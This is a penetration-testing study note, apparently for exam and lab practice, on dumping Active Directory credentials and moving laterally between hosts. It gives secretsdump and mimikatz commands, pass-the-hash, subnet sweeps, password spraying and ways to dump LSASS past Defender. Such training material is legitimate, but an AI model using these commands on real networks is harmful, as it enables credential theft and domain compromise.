---
tags: [ad]
---
# Credential Access & Lateral Movement

> Dump creds on an owned host, then reuse them to hop to the next host. This "loot → reuse → hop" loop *is* AD.
> Related: [[AD MOC]] · [[Kerberos Attacks]] · [[135-139-445 - SMB]] · [[Password Attacks MOC]] · [[Credential Hunting Windows]]

## Dumping credentials (once you have admin on a host)
```bash
# Remote, with admin creds/hash — dumps SAM + LSA + cached domain creds:
impacket-secretsdump corp.htb/user:pass@<host>
impacket-secretsdump -hashes :<NThash> corp.htb/user@<host>
```
On-host with mimikatz (SYSTEM):
```
privilege::debug
sekurlsa::logonpasswords          :: plaintext + NTLM from LSASS memory (logged-on users!)
sekurlsa::tickets /export         :: Kerberos tickets → pass-the-ticket
lsadump::sam                      :: local account hashes
lsadump::cache                    :: cached domain creds (crackable: mscash2, -m 2100)
```
LSASS is gold: it holds the **hashes/tickets of everyone currently logged in** — including admins who RDP'd in.
That's how a normal host yields a Domain Admin credential.

## The three ways to use a credential
1. **Plaintext password** → log in anywhere it's valid.
2. **NT hash → Pass-the-Hash** — authenticate *without cracking*:
   ```bash
   nxc smb <host> -u Administrator -H <NThash>
   impacket-psexec -hashes :<NThash> Administrator@<host>
   evil-winrm -i <host> -u Administrator -H <NThash>
   ```
3. **Kerberos ticket → Pass-the-Ticket / overpass-the-hash** — for Kerberos-only paths. → [[Kerberos Attacks]]

## Execution methods (get a shell on a remote host with creds/hash)
| Tool | Mechanism | Notes |
|---|---|---|
| `impacket-psexec` | drops a service, SYSTEM shell | noisy, reliable, touches disk |
| `impacket-wmiexec` | WMI, semi-interactive | quieter, no service |
| `impacket-smbexec` | services + SMB | alternative |
| `impacket-atexec` | scheduled task | one-shot commands |
| `evil-winrm` | WinRM (5985) | cleanest shell, needs WinRM + rights → [[5985 - WinRM]] |
| `nxc ... -x/-X` | cme/netexec command exec | great for sweeping many hosts |
All accept `-hashes`/`-H` for pass-the-hash.

## The sweep: find where a credential is admin
Every new credential → test it across the whole subnet:
```bash
nxc smb 10.10.10.0/24 -u user -p pass                 # "Pwn3d!" = local admin on that host
nxc smb 10.10.10.0/24 -u user -H <hash> --local-auth  # local account reuse (same local admin hash everywhere)
```
**Local admin password reuse** across machines is extremely common — one dumped local Administrator hash often
unlocks the whole subnet via PtH. → [[Password Attacks MOC]]

## Password spraying (careful)
```bash
nxc smb <dc> -u users.txt -p 'Winter2024!' --continue-on-success    # ONE password, many users
```
Check the lockout policy first (`--pass-pol`). One wrong loop can lock the domain — bad on the exam.

## The lateral-movement loop
```
own host  →  dump creds (secretsdump/mimikatz)  →  new hashes/passwords/tickets
    ▲                                                        │
    └──────  reuse (PtH/PtT/spray) to own the next host  ◄───┘
                         │
                         ▼  (repeat until you reach the DC → DCSync)
                  [[AD PrivEsc and Domain Dominance]]
```

## Pitfalls  #rabbit-hole
- Cracking a hash you could just **pass** — try PtH before wasting time on hashcat.
- Not sweeping a new cred across all hosts → missing the box where it's admin.
- Spraying without lockout awareness → locked accounts.
- LSASS dump blocked by Defender/Credential Guard → use `comsvcs.dll` minidump, `nanodump`, or SeBackup route.
  → [[Credential Hunting Windows]]
